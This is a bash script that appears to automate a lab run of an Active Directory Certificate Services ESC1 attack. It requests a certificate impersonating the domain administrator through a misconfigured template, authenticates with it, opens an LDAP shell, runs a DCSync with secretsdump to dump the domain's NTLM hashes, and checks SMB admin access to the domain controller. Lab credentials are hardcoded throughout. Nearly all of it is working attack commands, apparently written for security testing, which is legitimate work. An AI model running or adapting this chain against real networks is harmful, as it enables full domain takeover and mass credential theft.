#!/usr/bin/env bash
# W3 ESC1 follow-up: the cases the first run could not complete.
# A (transient RPC timeout), SID-only identity forcing, and the DCSync proof.
set -u
LABEL="${1:-escfull}"
DC=10.0.0.10
CA=10.0.0.11
CANAME=LAB-CA01-CA
UP='alice@lab.local'
PW='P@ssw0rd-alice'
DSID='S-1-5-21-1111111111-2222222222-3333333333'
WORK="$HOME/w3/esc1-$LABEL"
mkdir -p "$WORK"; cd "$WORK" || exit 1

run() {
  echo "==================================================================="
  echo "\$ $*"
  echo "-------------------------------------------------------------------"
  "$@" 2>&1
  echo "[exit=$?]"
  echo
}

echo "### ESC1 follow-up, label=$LABEL, $(date -u '+%Y-%m-%dT%H:%M:%SZ') UTC"

echo "########## A (retry). SAN UPN, no SID ##########"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template ESC1-SAN -upn 'administrator@lab.local' -out a-upn
if [ -f a-upn.pfx ]; then
  run certipy cert -pfx a-upn.pfx -nokey -out a-upn.crt
  echo "\$ openssl x509 -in a-upn.crt -noout -text | sed -n '/Subject Alternative Name/,+4p'"
  openssl x509 -in a-upn.crt -noout -text | sed -n '/Subject Alternative Name/,+4p'
  echo
  run certipy auth -pfx a-upn.pfx -dc-ip "$DC" -ns "$DC"
fi

echo "########## C2. SID-URL-only certificate, identity forced ##########"
run certipy auth -pfx c-sidonly.pfx -username 'administrator@lab.local' -domain lab.local -dc-ip "$DC" -ns "$DC"

echo "########## C3. SID-URL-only certificate over Schannel (LDAP) ##########"
echo "\$ echo whoami | certipy auth -pfx c-sidonly.pfx -ldap-shell -username administrator@lab.local"
echo 'whoami' | certipy auth -pfx c-sidonly.pfx -username 'administrator@lab.local' -domain lab.local \
    -dc-ip "$DC" -ns "$DC" -ldap-shell 2>&1 | tail -15

echo "########## B2 (retry). DCSync with the TGT obtained from the UPN+SID certificate ##########"
echo "\$ KRB5CCNAME=administrator.ccache secretsdump.py -k -no-pass lab.local/administrator@dc01.lab.local -just-dc-ntlm"
KRB5CCNAME="$WORK/administrator.ccache" timeout 240 secretsdump.py -k -no-pass \
    'lab.local/administrator@dc01.lab.local' -just-dc-ntlm 2>&1 | head -18
echo
echo "\$ KRB5CCNAME=administrator.ccache nxc smb dc01.lab.local -k --no-pass -c whoami"
KRB5CCNAME="$WORK/administrator.ccache" timeout 120 nxc smb dc01.lab.local -k --no-pass 2>&1 | tail -6

echo "########## D2. machine own the DC: machine TGT gives local admin? ##########"
echo "(dc01$ TGT from variant D, used against SMB)"
KRB5CCNAME="$WORK/dc01.ccache" timeout 120 nxc smb dc01.lab.local -k --no-pass 2>&1 | tail -8
echo
ls -la
